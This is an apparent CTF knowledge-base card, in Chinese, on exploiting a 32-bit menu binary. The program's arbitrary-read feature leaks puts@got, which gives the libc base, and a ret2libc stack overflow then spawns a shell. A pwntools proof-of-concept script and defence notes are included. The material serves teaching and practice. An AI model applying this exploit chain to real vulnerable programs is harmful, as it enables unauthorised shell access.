---
id: binary-pwn-stack-arbitrary-read-leak-ret2libc-32bit-menu
title: 菜单任意地址读（输入十进制地址回显内容）泄 puts@got：32 位栈溢出 ret2libc 取 shell
type: scenario
domain: binary
path: binary/pwn/stack
technique: i386-arbitrary-read-leak-ret2libc
tags:
- pwn
- stack
- ret2libc
- arbitrary-read
- got-leak
- i386
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-18'
updated: '2026-12-18'
verification:
  verified_by: V1371
  verified_at: '2026-12-18T17:48:25+08:00'
  notes: 已对照原文文字核对：菜单输入十进制地址回显内容作任意读、读 puts@got 求 puts 真实地址并算 system 与 /bin/sh、栈溢出 ret2libc 思路一致（原文完整 exp 在未下载的外链图中，未逐行比对；卡内偏移为示意）。
url: /docs/binary/pwn/stack/binary-pwn-stack-arbitrary-read-leak-ret2libc-32bit-menu/
draft: false
kb_aliases:
- 十进制地址读原语泄 GOT
- 任意地址读 + ret2libc
- 读内存功能泄漏 libc
---

## 一句话结论

程序带一个“输入十进制地址、回显该地址内容”的功能时，可把它当任意读原语，直接读 `puts@got` 得到 libc 中 puts 的真实地址；再配合栈溢出返回到 `system`（或用 `puts@plt`→`read`→`system` 的 ROP 链）并传 libc 里的 `/bin/sh` 地址，即可 32 位 ret2libc 取 shell。

## 原理

- “输入十进制地址 → 打印该地址内容”本质是任意地址读：把 GOT 表项的运行时地址（即 `puts@got` 里的 libc 地址）读出来，就得到 libc 中 `puts` 的真实地址。
- 知道 puts 真实地址后，减 libc 中 puts 的符号偏移 = libc 基址；`system` 与 `"/bin/sh"` 的地址同理（`libc.symbols['system']`、`libc.search('/bin/sh')`），无需泄漏栈或 canary 以外的信息。
- 溢出部分只需构造 32 位调用约定（栈传参）：`system("/bin/sh")` 需要 `system_addr` 后面紧跟 4 字节伪返回地址（如 `0xdeadbeef`）再跟 `binsh_addr`。
- 注意 32 位地址要换算成十进制发送（如 `0x0804A010` → `134521872`），返回的 4 字节用 `u32` 解包；若输出带换行或前缀，先对齐再取 4 字节。

## 触发条件

- 32 位 ELF 存在栈溢出且未开启 PIE（或已知 GOT 地址）与 Full RELRO（GOT 可读即可，读不要求可写）。
- 程序存在“读任意地址内容”的功能（如输入地址参数后打印内容）。
- 能获得与目标一致的 libc（凭泄露地址低 12 位在 libc-database 匹配，或程序自带 libc）。
- 存在 `/bin/sh` 字符串（libc 内或输入进 bss）。

## 利用步骤

1. `checksec` + IDA 确认溢出点、菜单中“输入十进制地址回显内容”的功能及 `puts@got` 地址。
2. 发送 `puts@got` 的十进制地址，接收 4 字节并用 `u32` 解出 `puts` 的真实地址。
3. 用 `libc = ELF('./libc.so.6')` 计算 `libc_base = puts_leak - libc.symbols['puts']`，再算 `system = libc_base + libc.symbols['system']`、`binsh = libc_base + next(libc.search(b'/bin/sh'))`。
4. 构造溢出 payload：`b'A' * offset + p32(system) + p32(0xdeadbeef) + p32(binsh)`。
5. 发送并 `p.interactive()` 拿 shell。

## PoC

```python
from pwn import *
context(arch='i386', os='linux')
elf = ELF('./chall'); libc = ELF('./libc.so.6')
p = process('./chall')

def leak(addr):
    p.recvuntil(b'...')            # 菜单提示按实际调整
    p.sendline(str(addr).encode()) # 输入十进制地址
    return u32(p.recv(4))

puts_leak = leak(elf.got['puts'])
libc_base = puts_leak - libc.symbols['puts']
system = libc_base + libc.symbols['system']
binsh  = libc_base + next(libc.search(b'/bin/sh'))

payload = b'A' * 44 + p32(system) + p32(0xdeadbeef) + p32(binsh)   # 偏移按实际溢出点替换
p.sendline(payload)
p.interactive()
```

（exp 仅见分析截图；此处按文中思路给最小示意，偏移与提示串需按二进制调整。）

## 变体与关联

- 变体：没有任意读时改用栈溢出 ROP 调 `puts@plt(puts@got)` 泄 libc，再返回 main 二次溢出（[[binary-pwn-stack-ret2libc-32bit-got-leak-libc-version-second-stage]]）。
- 变体：把任意读换成写（任意写 GOT 为 system）或读 `__libc_start_main`、`read` 等 GOT。
- 关联：[[binary-pwn-stack-ret2libc-no-binsh-gets-bss-two-stage]]、[[binary-pwn-stack-index-arbitrary-rw-main-frame-leak-ret2main-rop]]、[[binary-pwn-libc-got-plt-hijack-full-relro-bypass]]。

## 检测与防御

- 防御：开启 PIE + ASLR（GOT 地址与 libc 随机化）、Full RELRO、栈 Canary、NX；去掉“按地址读内存”这类调试接口。
- 检测：程序出现用户可控地址传入后被解引用读取的路径；审计菜单/调试功能中对输入地址是否校验范围。
